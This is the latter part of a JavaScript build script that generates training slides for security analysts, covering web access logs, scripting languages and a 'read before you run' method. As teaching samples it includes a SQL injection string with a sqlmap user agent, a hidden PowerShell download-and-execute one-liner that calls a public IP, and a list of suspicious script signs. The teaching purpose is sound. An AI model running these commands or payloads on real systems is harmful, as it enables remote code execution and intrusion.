      const x = M + i * (rw + 0.4);
      d.card(s, x, 4.45, rw, 1.75, { fill: 'FDEDEC', flat: true });
      await d.iconCircle(s, risky[i][3], x + 0.3, 4.7, 0.75, C.accent4);
      d.text(s, [{ text: risky[i][0], options: { fontFace: MONO, bold: true, color: C.accent4 } }, { text: '  →  ', options: { color: C.accent5 } }, { text: risky[i][1], options: { fontFace: MONO, bold: true, color: C.text2 } }], { x: x + 1.25, y: 4.7, w: rw - 1.45, h: 0.75, fontSize: 17, valign: 'middle' });
      d.text(s, risky[i][2], { x: x + 0.3, y: 5.55, w: rw - 0.6, h: 0.5, fontSize: 17, color: C.text1 });
    }
    d.text(s, [{ text: 'Watch for: ', options: { bold: true, color: C.accent4 } }, { text: 'rules labeled "temporary, for a vendor" that nobody removed', options: { color: C.accent5, italic: true } }], { x: M, y: 6.35, w: W - 2 * M, h: 0.4, fontSize: 15 });
  }

  // 11 — How a web request works
  {
    const s = d.add({ section: 'Web and Logs', tag: 'Web servers', title: 'How a Web Request Works', time: '8 min',
      say: "Every time someone opens a bank's website, five things happen. One: the browser asks DNS to turn the domain name into an IP address. Two: the browser connects to that web server, usually on port 443 for HTTPS. Three: the web server software, Apache, Nginx or IIS, receives the request and passes anything dynamic to the application, written in PHP, Python, Java or .NET. Four: the application queries the database, MySQL, PostgreSQL or MS SQL, for the data it needs. Five: the response goes back to the browser, and the web server writes one line in its access log. That log line is what you, the analyst, will read. Attacks travel this same path.",
      ask: "At which step does the access log entry get written?" });
    const steps = [['FaLaptop', 'Browser', 'User types the URL'], ['FaAddressBook', 'DNS', 'Domain → IP address'], ['FaServer', 'Web server', 'Apache, Nginx, IIS · port 443'], ['FaCode', 'Application', 'PHP, Python, Java, .NET'], ['FaDatabase', 'Database', 'MySQL, PostgreSQL, MS SQL']];
    const n = 5, gap = (W - 2 * M) / n, cy = 2.15;
    for (let i = 0; i < n; i++) {
      const cx = M + gap * i + gap / 2;
      await d.iconCircle(s, steps[i][0], cx - 0.55, cy, 1.1, i === 2 ? C.accent1 : C.text2);
      d.numberBadge(s, i + 1, cx + 0.3, cy - 0.12, 0.42, C.accent2);
      d.text(s, steps[i][1], { x: cx - 1.15, y: cy + 1.25, w: 2.3, h: 0.45, align: 'center', fontSize: 19, bold: true, color: C.text2 });
      d.text(s, steps[i][2], { x: cx - 1.15, y: cy + 1.7, w: 2.3, h: 0.7, align: 'center', fontSize: 14, color: C.accent5 });
      if (i < n - 1) d.arrow(s, cx + 0.7, cy + 0.55, cx + gap - 0.7, cy + 0.55, d.C.accent6, 2.5);
    }
    const wx = M + gap * 2 + gap / 2;
    s.addShape(S.LINE, { x: wx, y: cy + 2.45, w: 0, h: 0.5, line: { color: C.accent1, width: 2, dashType: 'dash', endArrowType: 'triangle' }, objectName: 'to-log' });
    d.terminal(s, M + 1.2, 5.1, W - 2 * M - 2.4, 1.35, [[{ text: '5 ', color: 'F2C14E', bold: true }, { text: 'response returns, and the web server writes one line to ' }, { text: 'access.log', color: '93C47D', bold: true }], [{ text: '192.0.2.44 - - [03/Nov/2026:08:05:40 +0800] "GET /loans.php HTTP/1.1" 200 4380', color: 'A9C6E8' }]], { fontSize: 14, title: '/var/log/apache2/access.log' });
  }

  // 12 — Reading a web access log (DEMO 2)
  {
    const s = d.add({ section: 'Web and Logs', tag: 'Web logs', cue: DEMO2, title: 'Reading a Web Access Log', time: '15 min (incl. live demo)',
      say: "Let's read one access log line slowly, field by field. First is the client IP, 198.51.100.23, who made the request. Then the timestamp, the 3rd of November at 9:15 in the morning, Philippine time. Then the request itself: a GET to login.php, but look at the parameter. 'admin', a quote, 'OR 1=1' is a classic SQL injection pattern, an attempt to trick the database into logging in without a password. Next, the status code: 403, forbidden, so the request was blocked. And last, the user agent: sqlmap, an automated attack tool. Status codes tell you whether an attempt worked: 200 means success, so a 200 on a suspicious request is the most urgent. Now watch the method on a full log.",
      ask: "Same request, but the status is 200 instead of 403. How does that change your priority?",
      do: 'DEMONSTRATE LIVE in the CTM Virtual Lab Workspace (Ubuntu demo tab, ~/demo), following Day02_Live_Demo_Script, Demo 2. It uses a separate demo log so Activity 2.3 stays fresh: do not reveal the answers to web_access.log. Reviewer video: Day02_Demo2_Web_Log_Investigation.mp4.' });
    d.terminal(s, M, 1.8, W - 2 * M, 1.2, [[{ text: '198.51.100.23', color: '6FA8DC', bold: true }, { text: ' - - ' }, { text: '[03/Nov/2026:09:15:02 +0800]', color: 'A9C6E8' }, { text: ' "GET /login.php?user=' }, { text: "admin' OR 1=1--", color: 'E06666', bold: true }, { text: ' HTTP/1.1" ' }, { text: '403', color: 'F2C14E', bold: true }, { text: ' 512 "-" ' }, { text: '"sqlmap/1.7"', color: 'E06666', bold: true }]], { fontSize: 15.5, title: 'access.log · line 4' });
    const fields = [['CLIENT IP', '198.51.100.23', 'Who made the request', C.accent1], ['TIMESTAMP', '03 Nov 09:15:02', 'When (+0800 = PH time)', C.accent5], ['REQUEST', "OR 1=1--", 'SQL injection pattern', C.accent4], ['STATUS', '403', 'Forbidden: it was blocked', C.accent2], ['USER-AGENT', 'sqlmap/1.7', 'Automated attack tool', C.accent4]];
    const cw = (W - 2 * M - 4 * 0.2) / 5;
    for (let i = 0; i < 5; i++) {
      const x = M + i * (cw + 0.2);
      s.addShape(S.LINE, { x: x + cw / 2, y: 3.0, w: 0, h: 0.2, line: { color: fields[i][3], width: 2 }, objectName: 'pointer' });
      d.card(s, x, 3.2, cw, 1.65, { fill: C.background1, line: 'D5E0EE', flat: true });
      d.text(s, fields[i][0], { x: x + 0.2, y: 3.3, w: cw - 0.4, h: 0.3, fontFace: MONO, fontSize: 11.5, bold: true, color: fields[i][3], charSpacing: 1 });
      d.text(s, fields[i][1], { x: x + 0.2, y: 3.6, w: cw - 0.4, h: 0.5, fontFace: MONO, fontSize: 15, bold: true, color: C.text2, valign: 'middle' });
      d.text(s, fields[i][2], { x: x + 0.2, y: 4.1, w: cw - 0.4, h: 0.7, fontSize: 14, color: C.accent5 });
    }
    d.text(s, 'STATUS CODES', { x: M, y: 5.08, w: 3, h: 0.35, fontFace: MONO, fontSize: 12, bold: true, color: C.accent5, charSpacing: 1 });
    const codes = [['200', 'OK: it worked', C.accent3], ['301', 'Moved / redirect', C.accent5], ['403', 'Forbidden: blocked', C.accent2], ['404', 'Not found', C.accent1], ['500', 'Server error', C.accent4]];
    const kw = (W - 2 * M - 4 * 0.2) / 5;
    for (let i = 0; i < 5; i++) {
      const x = M + i * (kw + 0.2);
      s.addShape(S.ROUNDED_RECTANGLE, { x, y: 5.5, w: kw, h: 0.85, rectRadius: 0.1, fill: { color: C.background2 }, line: { type: 'none' }, objectName: 'code-chip' });
      d.text(s, [{ text: codes[i][0], options: { fontFace: MONO, bold: true, color: codes[i][2], fontSize: 19, breakLine: true } }, { text: codes[i][1], options: { fontSize: 13, color: C.text2 } }], { x: x + 0.2, y: 5.5, w: kw - 0.3, h: 0.85, valign: 'middle' });
    }
    await d.iconAt(s, 'FaCirclePlay', M, 6.55, 0.26, '548235');
    d.text(s, [{ text: 'Live demo  ', options: { bold: true, color: C.accent3 } }, { text: 'CTM Virtual Lab Workspace · reviewer video: Day02_Demo2_Web_Log_Investigation.mp4', options: { color: C.accent5 } }], { x: M + 0.38, y: 6.5, w: 8, h: 0.36, fontSize: 13, valign: 'middle' });
  }

  // 13 — Scripting languages
  {
    const s = d.add({ section: 'Scripts', tag: 'Scripts', title: 'Scripting Languages Analysts Meet', time: '8 min',
      say: "You do not have to be a programmer, but you must recognize what a script is doing, because both sides use them. Administrators use PowerShell to manage Windows; attackers use it with options like dash EncodedCommand to hide what they run, dash WindowStyle Hidden, or DownloadString and IEX to pull code from the internet and run it. Python automates security tools, but a Python script in a temp folder opening network connections is suspicious. PHP runs websites, but an unknown PHP file in an upload folder containing eval or base64_decode is likely a web shell. VBScript and JavaScript attachments like invoice dot vbs are classic phishing. And unexpected Java jar files run from Downloads deserve a look.",
      ask: "An email attachment is named 'Payslip_November.js'. Which column does that belong in?" });
    const rows = [['PowerShell', 'Windows administration', '-EncodedCommand, -WindowStyle Hidden, DownloadString, IEX', 'FaWindows'], ['Python', 'Automation, security tools', 'Script in a temp folder opening network connections', 'FaPython'], ['PHP', 'Websites', 'Unknown .php in an upload folder with eval( or base64_decode(', 'FaPhp'], ['VBScript / JavaScript', 'Legacy automation, web pages', 'Email attachments like invoice.vbs or payslip.js', 'FaJs'], ['Java', 'Enterprise applications', 'Unexpected .jar files executed from Downloads', 'FaJava']];
    d.text(s, 'LEGITIMATE USE', { x: 4.1, y: 1.8, w: 3, h: 0.3, fontFace: MONO, fontSize: 12, bold: true, color: C.accent3, charSpacing: 1 });
    d.text(s, 'SUSPICIOUS SIGNS', { x: 7.35, y: 1.8, w: 4, h: 0.3, fontFace: MONO, fontSize: 12, bold: true, color: C.accent4, charSpacing: 1 });
    for (let i = 0; i < 5; i++) {
      const y = 2.2 + i * 0.9;
      await d.iconCircle(s, rows[i][3], M, y + 0.05, 0.65, C.text2);
      d.text(s, rows[i][0], { x: M + 0.85, y, w: 2.6, h: 0.75, fontSize: 18, bold: true, color: C.text2, valign: 'middle' });
      s.addShape(S.ROUNDED_RECTANGLE, { x: 4.1, y, w: 3.0, h: 0.75, rectRadius: 0.08, fill: { color: 'EAF2E3' }, line: { type: 'none' }, objectName: 'legit' });
      d.text(s, rows[i][1], { x: 4.25, y, w: 2.75, h: 0.75, fontSize: 15, color: C.text2, valign: 'middle' });
      s.addShape(S.ROUNDED_RECTANGLE, { x: 7.35, y, w: W - M - 7.35, h: 0.75, rectRadius: 0.08, fill: { color: 'FDEDEC' }, line: { type: 'none' }, objectName: 'suspicious' });
      d.text(s, rows[i][2], { x: 7.5, y, w: W - M - 7.65, h: 0.75, fontSize: 14, color: C.text1, valign: 'middle', fontFace: i === 0 ? MONO : undefined });
    }
  }

  // 14 — Three questions (DEMO 3)
  {
    const s = d.add({ section: 'Scripts', tag: 'Scripts', cue: DEMO3, title: 'Three Questions for Any Script', time: '12 min (incl. live demo)',
      say: "Before you run any script, even one a colleague sends you, ask three questions. What does it read? What does it change? Where does it connect? Let's try them on two examples. Script A is a backup script. It reads the reports folder, it writes copies to the internal file server, and it connects only to that internal server. That fits a normal admin task. Script B is a one-line PowerShell command. It reads nothing locally, but it downloads code from a public IP address and immediately runs it in memory with IEX, so we cannot even see what it changes. Same three questions, two completely different answers. In the video you will see me read and run a small log script safely.",
      ask: "Script B runs at 2 AM on a teller's PC. Which of the three answers worries you most?",
      do: 'DEMONSTRATE LIVE in the CTM Virtual Lab Workspace (Ubuntu demo tab), following Day02_Live_Demo_Script, Demo 3. Finish by showing trainees the lab: day selector, missions, Lab Notebook, Export. Reviewer video: Day02_Demo3_Read_Before_You_Run.mp4.' });
    const qs = [['FaBookOpen', 'What does it READ?'], ['FaPenToSquare', 'What does it CHANGE?'], ['FaPlug', 'Where does it CONNECT?']];
    for (let i = 0; i < 3; i++) {
      const y = 1.85 + i * 0.72;
      await d.iconCircle(s, qs[i][0], M, y, 0.56, C.accent2);
      d.text(s, qs[i][1], { x: M + 0.75, y, w: 3.4, h: 0.56, fontSize: 19, bold: true, color: C.text2, valign: 'middle' });
    }
    const sx = 4.75, sw = W - M - sx;
    d.terminal(s, sx, 1.75, sw, 1.1, [[{ text: '# Script A: backup_reports.ps1', color: '93C47D' }], [{ text: 'Copy-Item C:\\Reports\\*.xlsx -Destination \\\\FILE-01\\backup\\' }]], { fontSize: 13.5, title: 'Script A' });
    d.terminal(s, sx, 2.98, sw, 1.5, [[{ text: '# Script B: found in a scheduled task', color: 'E06666' }], [{ text: 'powershell -w hidden "IEX (New-Object Net.WebClient).DownloadString(\'http://203.0.113.50/a.ps1\')"' }]], { fontSize: 13.5, title: 'Script B' });
    const tbl = [[th(''), th('Script A'), th('Script B')],
      [td('Reads', { bold: true, color: C.text2 }), td('C:\\Reports\\*.xlsx', { fontFace: MONO, fontSize: 14 }), td('Nothing local; downloads code', { fontSize: 14 })],
      [td('Changes', { bold: true, color: C.text2 }), td('Writes copies to the backup share', { fontSize: 14 }), td('Unknown: runs code in memory (IEX)', { fontSize: 14, color: C.accent4, bold: true })],
      [td('Connects', { bold: true, color: C.text2 }), td('Internal FILE-01 only', { fontSize: 14 }), td('Public IP 203.0.113.50', { fontFace: MONO, fontSize: 14, color: C.accent4, bold: true })],
      [td('Verdict', { bold: true, color: C.text2 }), td('Fits a normal admin task', { fontSize: 14, color: C.accent3, bold: true, fill: { color: 'EAF2E3' } }), td('Suspicious: escalate', { fontSize: 14, color: C.accent4, bold: true, fill: { color: 'FDEDEC' } })]];
    s.addTable(tbl, { x: M, y: 4.68, w: W - 2 * M, colW: [1.8, 4.6, 5.73], rowH: 0.4, border: { type: 'solid', pt: 0.75, color: 'D5E0EE' }, margin: [2, 8, 2, 8], objectName: 'script-table' });
  }

  // 15 — Lab time and wrap-up
  {
    const s = d.add({ layout: 'DARK_CLOSE', section: 'Wrap-up', tag: 'Wrap-up', cue: ACT, title: 'Lab Time and Wrap-up', time: '6 min',
      say: "Time to practice, and this afternoon everything happens in the CTM Virtual Lab. Open the lab link, sign in with your full name and your seat number, and you get your own Windows workstation and your own Ubuntu server in the browser. No VirtualBox needed. You have four activities. 2.1, the command lab, ninety minutes, on both of your hosts. 2.2, the network topology, with a partner. 2.3, the web access log investigation. And 2.4, read the monitoring script with the three questions before you run it. Each activity has its worksheet in your Lab Notebook. When you finish, press Export notebook and submit the file. Tomorrow, Day 3, we meet the attackers: the threat landscape and attack frameworks.",
      ask: "Which of today's three takeaways will you use first in Activity 2.3?",
      do: 'Confirm pairs for Activity 2.2 and re-post the CTM Virtual Lab link and seat numbers. Collect the exported Lab Notebooks (Day02_Lab_Notebook_<name>_SeatNN.doc) as Day 2 evidence; check Activity 2.1 against lab/trainer/Virtual_Lab_Answer_Key_Days_2-4.html.' });
    const lw = 7.1;
    d.card(s, M, 1.8, lw, 4.9, { fill: C.background1 });
    d.text(s, 'THIS AFTERNOON  ·  IN THE CTM VIRTUAL LAB', { x: M + 0.35, y: 2.0, w: lw - 0.7, h: 0.3, fontFace: MONO, fontSize: 12, bold: true, color: C.accent1, charSpacing: 1 });
    const acts = [['2.1', 'Windows and Linux Command Lab', 'your WKS-LAB + ubuntu-lab hosts', '90 min'], ['2.2', 'Reading a Network Topology', 'lab_network_topology.txt · pair', '45 min'], ['2.3', 'Web Access Log Investigation', 'web_access.log', '60 min'], ['2.4', 'Read and Run a Monitoring Script', 'log_counter.py + web_access.log', '45 min'], ['NB', 'Export notebook, Self-Check, Reflection', 'submit Day02_Lab_Notebook', 'last']];
    acts.forEach((a, i) => {
      const y = 2.45 + i * 0.82;
      s.addShape(S.ROUNDED_RECTANGLE, { x: M + 0.3, y, w: lw - 0.6, h: 0.7, rectRadius: 0.08, fill: { color: C.background2 }, line: { type: 'none' }, objectName: 'act-row' });
      d.text(s, a[0], { x: M + 0.45, y, w: 0.6, h: 0.7, fontFace: MONO, fontSize: 15, bold: true, color: C.accent1, valign: 'middle' });
      d.text(s, [{ text: a[1], options: { bold: true, color: C.text2, fontSize: 15, breakLine: true } }, { text: a[2], options: { color: C.accent5, fontSize: 12.5, fontFace: MONO } }], { x: M + 1.1, y, w: lw - 2.5, h: 0.7, valign: 'middle' });
      d.text(s, a[3], { x: M + lw - 1.3, y, w: 0.8, h: 0.7, fontFace: MONO, fontSize: 14, bold: true, color: C.text2, align: 'right', valign: 'middle' });
    });
    const rx = M + lw + 0.4, rw = W - M - rx;
    d.text(s, 'KEY TAKEAWAYS', { x: rx, y: 1.85, w: rw, h: 0.3, fontFace: MONO, fontSize: 12, bold: true, color: C.accent6, charSpacing: 1 });
    const tk = [['FaTerminal', 'Commands answer questions about a host'], ['FaDoorOpen', 'Every open or forwarded port is a door'], ['FaBookOpen', 'Read before you run']];
    for (let i = 0; i < 3; i++) {
      const y = 2.3 + i * 0.95;
      await d.iconCircle(s, tk[i][0], rx, y, 0.65, C.accent3);
      d.text(s, tk[i][1], { x: rx + 0.85, y, w: rw - 0.85, h: 0.65, fontSize: 17, color: C.background1, valign: 'middle', bold: true });
    }
    d.card(s, rx, 5.3, rw, 1.4, { fill: C.text2, flat: true, line: '3A5F8F' });
    d.text(s, [{ text: 'TOMORROW · DAY 3', options: { fontFace: MONO, fontSize: 12, bold: true, color: C.accent2, breakLine: true, charSpacing: 1 } }, { text: 'Threat Landscape and Attack Frameworks', options: { fontSize: 19, color: C.background1 } }], { x: rx + 0.3, y: 5.3, w: rw - 0.6, h: 1.4, valign: 'middle' });
  }

  return d.save(outDir);
}

module.exports = build;
if (require.main === module) build(process.argv[2] || 'out').catch((e) => { console.error(e); process.exit(1); });
